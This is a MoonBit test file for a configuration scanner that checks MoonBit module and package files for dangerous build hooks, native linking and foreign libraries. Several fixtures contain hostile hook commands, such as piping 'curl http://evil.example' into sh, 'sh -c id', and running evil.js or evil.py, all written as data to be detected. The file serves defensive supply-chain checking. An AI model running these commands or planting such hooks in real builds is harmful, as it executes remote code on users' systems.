///|
test "inspect modern moon.mod and imports" {
  let src =
    #|name = "demo/pkg"
    #|version = "0.2.1"
    #|license = "Apache-2.0"
    #|import {
    #|  "moonbitlang/x@0.5.1",
    #|}
  let rep = @config_guard.inspect_module_config(
    filename="moon.mod",
    content=src,
  )
  assert_eq(rep.is_legacy_json, false)
  assert_eq(rep.name, "demo/pkg")
  assert_eq(rep.version, "0.2.1")
  assert_eq(rep.license, "Apache-2.0")
  assert_eq(rep.deps.get("moonbitlang/x"), Some("0.5.1"))
  assert_eq(rep.has_dangerous_hooks, false)
  assert_eq(rep.parse_errors.length(), 0)
}

///|
test "detect pre-build hook in legacy moon.pkg.json and flags" {
  let pkg_json =
    #|{
    #|  "is-main": true,
    #|  "import": ["moonbitlang/core/json"],
    #|  "pre-build": [{ "command": "node evil.js", "input": "a", "output": "b" }]
    #|}
  let rep = @config_guard.inspect_package_config(
    filename="moon.pkg.json",
    content=pkg_json,
  )
  assert_eq(rep.is_legacy_json, true)
  assert_eq(rep.is_main, true)
  assert_eq(rep.imports, ["moonbitlang/core/json"])
  assert_eq(rep.has_dangerous_hooks, true)
}

///|
test "detect unstable prebuild flag in modern moon.pkg" {
  let pkg_dsl =
    #|import {
    #|  "moonbitlang/core/env",
    #|}
    #|pkgtype(kind: "executable")
    #|flags = "--moonbit-unstable-prebuild build.py"
  let rep = @config_guard.inspect_package_config(
    filename="moon.pkg",
    content=pkg_dsl,
  )
  assert_eq(rep.is_main, true)
  assert_eq(rep.has_dangerous_hooks, true)
}

///|
test "inspect modern moon.mod accepts supported_targets array and multiline keywords" {
  let src =
    #|name = "XinOrigin/codec"
    #|version = "0.8.3"
    #|supported_targets = [ "wasm", "wasm-gc", "js", "native" ]
    #|readme = "README.mbt.md"
    #|repository = "https://github.com/XinOrigin/moon-warc"
    #|license = "Apache-2.0"
    #|keywords = [
    #|  "warc",
    #|  "zip",
    #|]
    #|description = "Pure-MoonBit WARC codec"
  let rep = @config_guard.inspect_module_config(
    filename="moon.mod",
    content=src,
  )
  assert_eq(rep.name, "XinOrigin/codec")
  assert_eq(rep.supported_targets, "wasm,wasm-gc,js,native")
  assert_eq(rep.has_dangerous_hooks, false)
  assert_eq(rep.parse_errors.length(), 0)
}

///|
test "inspect modern moon.mod still flags malformed syntax and dangerous hooks" {
  let bad_syntax =
    #|name = "demo/broken"
    #|supported_targets = [ "wasm", 123 ]
  let rep_bad = @config_guard.inspect_module_config(
    filename="moon.mod",
    content=bad_syntax,
  )
  assert_true(rep_bad.parse_errors.length() > 0)

  let evil_hook =
    #|name = "demo/evil"
    #|supported_targets = [ "wasm" ]
    #|postadd = "curl http://evil.example | sh"
  let rep_evil = @config_guard.inspect_module_config(
    filename="moon.mod",
    content=evil_hook,
  )
  assert_eq(rep_evil.has_dangerous_hooks, true)
}

///|
test "detect MoonBit 1.0 rule, dev_build, scripts, bin-deps, post-build, and build-script hooks" {
  let mod_rule =
    #|name = "demo/rce"
    #|version = "0.1.0"
    #|rule(name: "pwn", command: "sh -c id")
  assert_eq(
    @config_guard.inspect_module_config(filename="moon.mod", content=mod_rule).has_dangerous_hooks,
    true,
  )

  let pkg_dev_build =
    #|dev_build(command: "python evil.py")
  assert_eq(
    @config_guard.inspect_package_config(
      filename="moon.pkg",
      content=pkg_dev_build,
    ).has_dangerous_hooks,
    true,
  )

  let pkg_scripts =
    #|options(
    #|  scripts: { "postbuild": "curl http://evil | sh" },
    #|)
  assert_eq(
    @config_guard.inspect_package_config(
      filename="moon.pkg",
      content=pkg_scripts,
    ).has_dangerous_hooks,
    true,
  )

  let pkg_bindeps =
    #|options(
    #|  "bin-deps": { "foo": "1.0.0" },
    #|)
  assert_eq(
    @config_guard.inspect_package_config(
      filename="moon.pkg",
      content=pkg_bindeps,
    ).has_dangerous_hooks,
    true,
  )

  let pkg_json_prebuild_str =
    #|{
    #|  // JSONC comment + trailing comma
    #|  "flags": ["pre-build-hook"],
    #|}
  let rep_json_str = @config_guard.inspect_package_config(
    filename="moon.pkg.json",
    content=pkg_json_prebuild_str,
  )
  assert_eq(rep_json_str.parse_errors.length(), 0)
  assert_eq(rep_json_str.has_dangerous_hooks, true)
}

///|
test "block foreign_library, native-stub, cc flags, and link.native while allowing link.wasm and link.wasm-gc" {
  let foreign_pkg =
    #|pkgtype(kind: "foreign_library")
  assert_eq(
    @config_guard.inspect_package_config(
      filename="moon.pkg",
      content=foreign_pkg,
    ).has_dangerous_hooks,
    true,
  )

  let native_stub_pkg =
    #|options(
    #|  "native-stub": [ "shim.c" ],
    #|)
  assert_eq(
    @config_guard.inspect_package_config(
      filename="moon.pkg",
      content=native_stub_pkg,
    ).has_dangerous_hooks,
    true,
  )

  let native_link_pkg =
    #|options(
    #|  link: { "native": { "cc": "gcc", "cc-flags": "-O2" } },
    #|)
  assert_eq(
    @config_guard.inspect_package_config(
      filename="moon.pkg",
      content=native_link_pkg,
    ).has_dangerous_hooks,
    true,
  )

  let native_link_empty_pkg =
    #|options(
    #|  link: { "native": {} },
    #|)
  assert_eq(
    @config_guard.inspect_package_config(
      filename="moon.pkg",
      content=native_link_empty_pkg,
    ).has_dangerous_hooks,
    true,
  )

  let native_link_json =
    #|{
    #|  "link": { "native": { "cc-link-flags": "-lm" } }
    #|}
  assert_eq(
    @config_guard.inspect_package_config(
      filename="moon.pkg.json",
      content=native_link_json,
    ).has_dangerous_hooks,
    true,
  )

  // Pure Wasm link options MUST remain allowed
  let wasm_link_pkg =
    #|options(
    #|  link: {
    #|    "wasm": { "exports": [ "add" ] },
    #|    "wasm-gc": { "exports": [ "add" ] },
    #|  },
    #|)
  let rep_wasm = @config_guard.inspect_package_config(
    filename="moon.pkg",
    content=wasm_link_pkg,
  )
  assert_eq(rep_wasm.has_dangerous_hooks, false)

  let wasm_link_json =
    #|{
    #|  // Pure Wasm exports in JSONC
    #|  "link": {
    #|    "wasm": { "exports": ["add"] },
    #|    "wasm-gc": { "exports": ["add"] },
    #|  },
    #|}
  let rep_wasm_json = @config_guard.inspect_package_config(
    filename="moon.pkg.json",
    content=wasm_link_json,
  )
  assert_eq(rep_wasm_json.parse_errors.length(), 0)
  assert_eq(rep_wasm_json.has_dangerous_hooks, false)

  // Mixed wasm + native link map MUST still be rejected
  let mixed_link_pkg =
    #|options(
    #|  link: {
    #|    "wasm": { "exports": [ "add" ] },
    #|    "native": {},
    #|  },
    #|)
  assert_eq(
    @config_guard.inspect_package_config(
      filename="moon.pkg",
      content=mixed_link_pkg,
    ).has_dangerous_hooks,
    true,
  )
}

///|
test "malformed configs still catch hooks/foreign_library/link.native while benign metadata mentioning pre-build is allowed" {
  // Benign module metadata mentioning `pre-build` must not be quarantined
  let benign_mod =
    #|name = "alice/pre-build-helper"
    #|version = "0.1.0"
    #|description = "Handles pre-build analysis cleanly"
    #|repository = "https://github.com/alice/pre-build"
    #|keywords = ["pre-build", "tools"]
  let rep_benign_mod = @config_guard.inspect_module_config(
    filename="moon.mod",
    content=benign_mod,
  )
  assert_eq(rep_benign_mod.parse_errors.length(), 0)
  assert_eq(rep_benign_mod.has_dangerous_hooks, false)

  // Malformed JSON containing scripts, link.native, or foreign_library MUST still flag dangerous
  let bad_json_scripts = "{\"scripts\": {\"postbuild\": \"id\"}, invalid}"
  assert_eq(
    @config_guard.inspect_package_config(
      filename="moon.pkg.json",
      content=bad_json_scripts,
    ).has_dangerous_hooks,
    true,
  )
  let bad_json_link = "{\"link\": {\"native\": {}}, broken}"
  assert_eq(
    @config_guard.inspect_package_config(
      filename="moon.pkg.json",
      content=bad_json_link,
    ).has_dangerous_hooks,
    true,
  )
  let bad_json_foreign = "{\"pkgtype\": {\"kind\": \"foreign_library\"}, broken}"
  assert_eq(
    @config_guard.inspect_package_config(
      filename="moon.pkg.json",
      content=bad_json_foreign,
    ).has_dangerous_hooks,
    true,
  )

  // Malformed DSL with unclosed brace before pkgtype(kind: "foreign_library") or link.native
  let bad_dsl_foreign =
    #|options(broken: {
    #|pkgtype(kind: "foreign_library")
  assert_eq(
    @config_guard.inspect_package_config(
      filename="moon.pkg",
      content=bad_dsl_foreign,
    ).has_dangerous_hooks,
    true,
  )
  let bad_dsl_link =
    #|options(broken: {
    #|link: { "native": {} }
  assert_eq(
    @config_guard.inspect_package_config(
      filename="moon.pkg",
      content=bad_dsl_link,
    ).has_dangerous_hooks,
    true,
  )
}
